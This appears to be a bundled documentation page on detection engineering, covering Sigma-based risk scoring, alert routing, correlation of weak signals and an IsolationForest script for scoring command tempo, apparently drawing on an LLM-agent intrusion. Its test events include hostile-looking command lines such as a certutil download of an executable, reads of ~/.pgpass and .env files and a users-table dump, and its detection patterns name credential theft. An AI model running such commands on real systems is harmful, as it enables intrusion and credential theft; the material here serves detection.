var e=`---
icon: tune
title: Risk scoring and routing
description: Score each alert from severity, measured precision and asset criticality, route it by score, chain weak signals and score tempo in Python.
badges: ["level", "custom attributes", "value_count", "IsolationForest"]
---

Routing on \`level\` alone pages on-call for a noisy medium rule on a kiosk and files a precise rule on a domain controller in a weekly queue.

> [!TIP] Do this
> 1. Give every rule a \`level\` and a measured \`precision\`, and keep asset criticality in a lookup.
> 2. Compute \`risk_score\` in a pipeline template and route on it.
> 3. Chain quiet rules with a \`value_count\` correlation over distinct rule names per host.
> 4. Score tempo outside the SIEM and alert on the scores with Sigma.

## Scoring each alert

| Input | Source | Owner | Values |
| --- | --- | --- | --- |
| Severity | Sigma \`level\` | Rule author | \`informational\` 10, \`low\` 25, \`medium\` 50, \`high\` 75, \`critical\` 100 |
| Confidence | \`precision\`, true positives over closed alerts in 90 days | Detection engineering | New rule 0.1, tuned behaviour rule 0.4, indicator of compromise (IOC) match 0.9 |
| Criticality | \`asset_criticality\` lookup on host or user | Asset or identity team | Workstation 1, server or admin 2, domain controller or tier-0 identity 3 |

\`risk_score = severity × precision × criticality\`, so a tuned medium rule scores 60 on a domain controller and 20 on a laptop. Measure precision from closed tickets, as guesses drift toward hope.

Keep precision in a custom top-level key, which a [pipeline template](/docs/pipelines#settings-per-rule) reads as a custom attribute. A tag can't be multiplied and a lookup keyed on title breaks on a rename.

\`\`\`sigma live targets="splunk" focus="5,12-14"
title: Certutil download
logsource:
  product: windows
  category: process_creation
precision: 0.4
detection:
  selection:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains: '-urlcache'
  condition: selection
level: medium
tags:
  - attack.t1105
  - attack.command-and-control
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "download", "Computer": "dc01.contoso.com", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -urlcache -split -f http://203.0.113.10/a.exe a.exe"},
  {"_expect": false, "_note": "certificate check", "Computer": "ws12.contoso.com", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -verify cert.cer"}
]
\`\`\`
\`\`\`yaml pipeline target=splunk focus="4-5,10-12,16-21"
name: Risk score and route
priority: 100
vars:
  precision: 0.1
  severity: {informational: 10, low: 25, medium: 50, high: 75, critical: 100}
postprocessing:
  - id: risk_score
    type: template
    template: |-
      {%- set sev = pipeline.vars.severity[rule.level.name | lower] -%}
      {%- set prec = rule.custom_attributes.get("precision", pipeline.vars.precision) -%}
      {%- set hunt = "detection.threat-hunting" in rule.tags | map("string") | list -%}
      {{ query }}
      | lookup asset_criticality host AS Computer OUTPUT criticality
      | eval risk_score={{ sev * prec }}*coalesce(criticality, 2)
      {% if hunt -%}
      | eval route="hunt"
      {%- elif rule.level.name == "INFORMATIONAL" -%}
      | eval route="risk"
      {%- else -%}
      | eval route=case(risk_score>=60, "page", risk_score>=30, "ticket", risk_score>=5, "risk", true(), "drop")
      {%- endif %}
\`\`\`

Delete \`precision\` and the default 0.1 stops an unmeasured rule paging anyone. \`level: informational\` forces the \`risk\` route so a [correlation](#chaining-weak-signals) still sees the match.

## Routing by score

| Route | Score | Example (score) | Action |
| --- | --- | --- | --- |
| Page | 60 and above | \`critical\`, precision 0.4, domain controller (120) | On-call, minutes |
| Ticket | 30 to 59 | \`medium\`, precision 0.4, server (40) | security operations centre (SOC) queue, same day |
| Risk bucket | 5 to 29, or \`informational\` | Habit rule | Counted by correlations only |
| Hunt queue | \`detection.threat-hunting\` tag | SigmaHQ \`rules-threat-hunting\` rule | Weekly review by a hunter |
| Drop | Below 5 | \`high\`, precision 0.02, workstation (1.5) | Rewrite or delete the rule |

Move the thresholds until on-call reads every page in full. Rewrite a rule that keeps landing in drop higher up the [Pyramid of Pain](/docs/principles/behaviour), or delete it.

## Chaining weak signals

Make each common behaviour a \`level: informational\` rule with a \`name\`, and count distinct rule names per host with \`value_count\`. Counting events or summing scores fails, as one rule firing hundreds of times on admin work crosses any threshold.

The example is the LLM agent in Sysdig's write-up of a May 2026 intrusion, from a marimo CVE to a dumped PostgreSQL database in about an hour. It reads output into its context, so it caps output and discards errors.

| Habit | Reason | Admins do it |
| --- | --- | --- |
| Quoted heredoc, \`<<'EOF'\` | Several statements in one tool call | Sometimes |
| \`\\| head -n 30\` | Fits the context window | Often |
| \`psql -P pager=off\` | \`less\` would block the shell | Rarely |
| \`2>/dev/null\` on recon | Keeps errors out of the context | Often |

\`\`\`sigma live targets="splunk,esql" focus="8-12,61-73"
title: Quoted heredoc in a command line
id: 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a01
name: shaping_quoted_heredoc
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|contains:
      - "<<'EOF'"
      - "<< 'EOF'"
  condition: selection
level: informational
---
title: Output capped with head
id: 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a02
name: shaping_head_cap
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|re: '\\|\\s*head\\s+-(n\\s*)?[0-9]+'
  condition: selection
level: informational
---
title: psql with the pager disabled
id: 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a03
name: shaping_psql_pager_off
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|contains|all:
      - 'psql'
      - 'pager=off'
  condition: selection
level: informational
---
title: Recon with errors discarded
id: 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a04
name: shaping_quiet_recon
logsource:
  product: linux
  category: process_creation
detection:
  selection_quiet:
    CommandLine|contains: '2>/dev/null'
  selection_recon:
    CommandLine|contains:
      - 'find / '
      - 'cat /etc/passwd'
      - '.pgpass'
      - 'uname -a'
  condition: all of selection_*
level: informational
---
title: Agent shaping habits on one host
name: agent_shaping_habits
correlation:
  type: value_count
  rules:
    - shaping_quoted_heredoc
    - shaping_head_cap
    - shaping_psql_pager_off
    - shaping_quiet_recon
  group-by:
    - Computer
  timespan: 30m
  condition:
    field: event_type
    gte: 3
level: high
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "agent recon", "Computer": "app-01", "User": "www-data", "CommandLine": "bash -c \\"find / -name '*.env' 2>/dev/null | head -n 30\\""},
  {"_expect": true, "_note": "agent credential read", "Computer": "app-01", "User": "www-data", "CommandLine": "bash -c \\"cat ~/.pgpass 2>/dev/null\\""},
  {"_expect": true, "_note": "agent table dump", "Computer": "app-01", "User": "www-data", "CommandLine": "bash -c \\"psql -h db.contoso.local -U app -d app -P pager=off <<'EOF'\\nSELECT * FROM users LIMIT 50;\\nEOF\\""},
  {"_expect": true, "_note": "admin, one habit, counted", "Computer": "app-02", "User": "alice", "CommandLine": "bash -c \\"journalctl -u nginx | head -n 50\\""},
  {"_expect": false, "_note": "build job heredoc, filtered", "Computer": "build-07", "User": "svc_ansible", "CommandLine": "bash -c \\"cat > /etc/app.conf <<'EOF'\\nport=8080\\nEOF\\""},
  {"_expect": false, "_note": "plain recon", "Computer": "app-02", "User": "alice", "CommandLine": "uname -a"}
]
\`\`\`
\`\`\`yaml filter focus="11-13"
title: Configuration management heredocs
logsource:
  product: linux
  category: process_creation
filter:
  rules:
    - 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a01 # Quoted heredoc in a command line
    - 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a02 # Output capped with head
    - 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a04 # Recon with errors discarded
  selection:
    User: 'svc_ansible'
    Computer|startswith: 'build-'
  condition: not selection
\`\`\`

\`app-02\` shows one habit and stays below 3. The [filter](/docs/pipelines/filters) needs both the service account and a build host, so a stolen \`svc_ansible\` password used on \`app-01\` still counts.

> [!FIELD] Splunk Threat Research, 2023
> ESCU's [Windows Common Abused Cmd Shell Risk Behavior](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_common_abused_cmd_shell_risk_behavior.yml) fires on four or more distinct rules per host and notes production may need more.

Sigma has no standard field for the matched rule. Splunk output sets \`event_type\` to the rule name, so \`dc(event_type)\` works, and [risk-based alerting](/docs/splunk/tuning#risk-based-alerting) does the same job. ES|QL joins the base rules with \`or\` and sets no such field, so on Elastic emit each base rule as a building block rule (\`generate: true\`) and count distinct \`kibana.alert.rule.name\` per \`host.name\` in \`.alerts-security.alerts-*\`.

Take the window from the attacker's tempo ([machine-speed sessions](/docs/deeper/machine-speed)). For the threshold, run the correlation with \`gte: 1\` for a month and alert one above the busiest legitimate host. Splunk and ES|QL count in fixed buckets, so a burst from 10:28 to 10:33 splits in two unless a second correlation uses a 2-hour window.

## Scoring anomalies in Python

Sigma can't compute a rate across rows. This script scores 5-minute sessions with scikit-learn on a Basic cluster, where Elastic's anomaly jobs need Platinum, and writes the scores back. Use [RITA](https://github.com/activecm/rita) for beacons.

\`\`\`python
import sys
from collections import defaultdict
from datetime import datetime, timezone
import numpy as np
from sklearn.ensemble import IsolationForest
from elasticsearch import Elasticsearch, helpers

ESQL = """FROM logs-endpoint.events.process-*
| WHERE @timestamp > NOW() - 1 hour AND event.type == "start"
| KEEP @timestamp, host.name, user.name, process.command_line
| SORT @timestamp | LIMIT 10000"""

def fetch(es):
    resp = es.esql.query(query=ESQL)
    names = [c["name"] for c in resp["columns"]]
    for row in resp["values"]:
        r = dict(zip(names, row))
        ts = datetime.fromisoformat(r["@timestamp"].replace("Z", "+00:00")).timestamp()
        yield r["host.name"], r["user.name"], ts, r["process.command_line"]

def features(events):
    sessions = defaultdict(list)  # (host, user, 5-minute window) -> events
    for host, user, ts, cmd in events:
        sessions[(host, user, int(ts // 300) * 300)].append((ts, cmd))
    keys, rows = [], []
    for key, ev in sessions.items():
        ts = sorted(t for t, _ in ev)
        gap = float(np.median(np.diff(ts))) if len(ts) > 1 else 300.0
        keys.append(key)
        rows.append([len(ev), len({c for _, c in ev}), np.log10(gap + 0.01)])
    return keys, np.array(rows)

def score(X):
    model = IsolationForest(n_estimators=200, contamination="auto", random_state=0)
    model.fit(X)
    return model.score_samples(X)  # lower = more anomalous, about -1 to 0

def write(es, keys, X, scores):
    actions = ({"_index": "anomaly-scores-" + datetime.now(timezone.utc).strftime("%Y.%m.%d"),
                "_source": {"@timestamp": datetime.fromtimestamp(w, timezone.utc).isoformat(),
                            "host": {"name": h}, "user": {"name": u},
                            "command_count": int(x[0]), "distinct_commands": int(x[1]),
                            "median_gap_s": round(10 ** x[2] - 0.01, 3), "anomaly_score": round(float(s), 3)}}
               for (h, u, w), x, s in zip(keys, X, scores))
    return helpers.bulk(es, actions)

def synthetic(rng):
    base = 1_800_000_000  # human sessions: 3 to 40 commands, gaps of 2 to 60 seconds
    for i in range(400):
        t, n = base + i * 300, rng.integers(3, 40)
        for g in rng.exponential(15, n) + 2:
            t += g
            yield f"ws{i % 40:02d}.contoso.com", f"user{i % 25}", t, f"cmd{rng.integers(0, 12)}"
    for i in range(4):  # agent sessions: 30 to 60 distinct commands, sub-second gaps
        t = base + 120_000 + i * 300
        for j in range(rng.integers(30, 60)):
            t += rng.uniform(0.2, 0.9)
            yield "srv01.contoso.com", "svc_build", t, f"agentcmd{j}"

if __name__ == "__main__":
    if len(sys.argv) > 1:  # python score.py https://es.example.com:9200
        es = Elasticsearch(sys.argv[1], api_key=input("API key: "))
        keys, X = features(fetch(es))
        print(write(es, keys, X, score(X)))
    else:
        keys, X = features(synthetic(np.random.default_rng(7)))
        s = score(X)
        print(f"{len(keys)} sessions; score min {s.min():.3f}, median {np.median(s):.3f}")
        for i in np.argsort(s)[:6]:
            print(f"{s[i]:.3f}  {keys[i][0]:<18} {keys[i][1]:<9} cmds={int(X[i,0]):>2} "
                  f"distinct={int(X[i,1]):>2} median_gap={10 ** X[i,2] - 0.01:.2f}s")
\`\`\`

Run \`python score.py https://es.example.com:9200\` from cron every 5 minutes, or with no argument to score synthetic sessions. It pulls raw rows because ES|QL can't aggregate a median gap, and logs the gap so 0.3 and 3 seconds aren't neighbours.

\`\`\`text
684 sessions; score min -0.828, median -0.439
-0.828  srv01.contoso.com  svc_build cmds=41 distinct=41 median_gap=0.49s
-0.824  srv01.contoso.com  svc_build cmds=39 distinct=39 median_gap=0.49s
-0.816  srv01.contoso.com  svc_build cmds=37 distinct=37 median_gap=0.54s
-0.794  srv01.contoso.com  svc_build cmds=32 distinct=32 median_gap=0.61s
-0.627  ws38.contoso.com   user13    cmds= 2 distinct= 2 median_gap=2.09s
-0.625  ws38.contoso.com   user8     cmds= 1 distinct= 1 median_gap=300.00s
\`\`\`

The four agent sessions rank first. The one-command session at -0.625 is rare and harmless, so the alert rule also requires a short gap.

\`\`\`sigma live targets="splunk,esql" focus="2,8-9"
title: Machine-tempo command session
name: machine_tempo_session
logsource:
  product: anomaly
  service: isolation_forest
detection:
  selection:
    anomaly_score|lt: -0.7
    median_gap_s|lt: 1
  condition: selection
level: low
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "agent session", "host": "srv01.contoso.com", "anomaly_score": -0.828, "median_gap_s": 0.49, "command_count": 41},
  {"_expect": false, "_note": "rare but slow", "host": "ws38.contoso.com", "anomaly_score": -0.625, "median_gap_s": 300.0, "command_count": 1},
  {"_expect": false, "_note": "fast but common", "host": "ws12.contoso.com", "anomaly_score": -0.41, "median_gap_s": 0.8, "command_count": 3},
  {"_expect": false, "_note": "ordinary session", "host": "ws05.contoso.com", "anomaly_score": -0.44, "median_gap_s": 14.2, "command_count": 12}
]
\`\`\`

Before reading on, try \`anomaly_score|lt: -0.6\` alone and see which session matches. Point the rule at \`anomaly-scores-*\` with a [pipeline](/docs/pipelines) that sets the index, and keep it at \`level: low\` so it routes to the risk bucket. To chain it, add \`machine_tempo_session\` to the correlation's \`rules\` and alias \`host.name\` to \`Computer\`.

The threshold uses raw \`score_samples\`, and \`contamination\` only moves \`offset_\`, so -0.7 keeps its meaning. Exclude CI and Ansible accounts with a [filter](/docs/pipelines/filters) but keep them in training, train on a rolling week, and run the rule as a hunting feed for two weeks before it joins a correlation.

## References

- [Sigma correlation rules specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-correlation-rules-specification.md)
- [Sysdig: AI agent at the wheel](https://www.sysdig.com/blog/ai-agent-at-the-wheel-how-an-attacker-used-llms-to-move-from-a-cve-to-an-internal-database-in-4-pivots)
- [Elastic: About building block rules](https://www.elastic.co/guide/en/security/current/building-block-rule.html)
- [scikit-learn source: IsolationForest offset_ and contamination](https://github.com/scikit-learn/scikit-learn/blob/main/sklearn/ensemble/_iforest.py)
`;export{e as default};
//# sourceMappingURL=scoring-CY5zSc0E.js.map